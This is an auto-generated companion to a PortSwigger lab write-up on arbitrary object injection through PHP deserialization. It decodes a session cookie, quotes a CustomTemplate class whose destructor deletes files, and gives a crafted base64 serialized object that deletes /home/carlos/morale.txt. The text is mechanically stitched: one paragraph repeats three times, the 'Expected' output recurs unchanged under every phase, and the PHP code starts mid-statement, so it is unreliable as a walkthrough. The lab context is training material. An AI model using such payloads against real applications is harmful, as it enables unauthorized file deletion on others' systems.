# Arbitrary object injection in PHP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6E3EB6E9B5263679`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Insecure-Deserialization/Deserial-4/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-4/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Arbitrary object injection in PHP! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Arbitrary object injection in PHP! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Arbitrary object injection in PHP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, file

## Phases

### exploitation: Exploitation

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is base64's padding character. Let's base64 decode that: Also, in the Burp Suite's site map, I found there is a PHP file called CustomTemplate.php: Let's send that request to Burp Suite Repeater: In here, we can try to read the source code: The ~ worked! /libs/CustomTemplate.php: The PHP comment looks sussy

Documented artifact:
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJ6eTlwcGwxMXF0c3FpZWR6N2h3bWZiamR3eWdlcDUxZiI7fQ==

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Serialized: 
string(79) "O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}"
[+] Base64 encoded: 
TzoxNDoiQ3VzdG9tVGVtcGxhdGUiOjE6e3M6MTQ6ImxvY2tfZmlsZV9wYXRoIjtzOjIzOiIvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dCI7fQ==

### exploitation: Exploitation (command 2)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is base64's padding character. Let's base64 decode that: Also, in the Burp Suite's site map, I found there is a PHP file called CustomTemplate.php: Let's send that request to Burp Suite Repeater: In here, we can try to read the source code: The ~ worked! /libs/CustomTemplate.php: The PHP comment looks sussy

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# echo 'Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJ6eTlwcGwxMXF0c3FpZWR6N2h3bWZiamR3eWdlcDUxZiI7fQ==' | base64 -d
O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"zy9ppl11qtsqiedz7hwmfbjdwygep51f";}

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Serialized: 
string(79) "O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}"
[+] Base64 encoded: 
TzoxNDoiQ3VzdG9tVGVtcGxhdGUiOjE6e3M6MTQ6ImxvY2tfZmlsZV9wYXRoIjtzOjIzOiIvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dCI7fQ==

### exploitation: Exploitation (command 3)

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is base64's padding character. Let's base64 decode that: Also, in the Burp Suite's site map, I found there is a PHP file called CustomTemplate.php: Let's send that request to Burp Suite Repeater: In here, we can try to read the source code: The ~ worked! /libs/CustomTemplate.php: The PHP comment looks sussy

```php
template_file_path = $template_file_path;
        $this->lock_file_path = $template_file_path . ".lock";
    }

    private function isTemplateLocked() {
        return file_exists($this->lock_file_path);
    }

    public function getTemplate() {
        return file_get_contents($this->template_file_path);
    }

    public function saveTemplate($template) {
        if (!isTemplateLocked()) {
            if (file_put_contents($this->lock_file_path, "") === false) {
                throw new Exception("Could not write to " . $this->lock_file_path);
            }
            if (file_put_contents($this->template_file_path, $template) === false) {
                throw new Exception("Could not write to " . $this->template_file_path);
            }
        }
    }

    function __destruct() {
        // Carlos thought this would be a good idea
        if (file_exists($this->lock_file_path)) {
            unlink($this->lock_file_path);
        }
    }
}

?>
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# php serialization.php
[+] Serialized: 
string(79) "O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}"
[+] Base64 encoded: 
TzoxNDoiQ3VzdG9tVGVtcGxhdGUiOjE6e3M6MTQ6ImxvY2tfZmlsZV9wYXRoIjtzOjIzOiIvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dCI7fQ==

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Insecure-Deserialization/Deserial-4/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-4/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
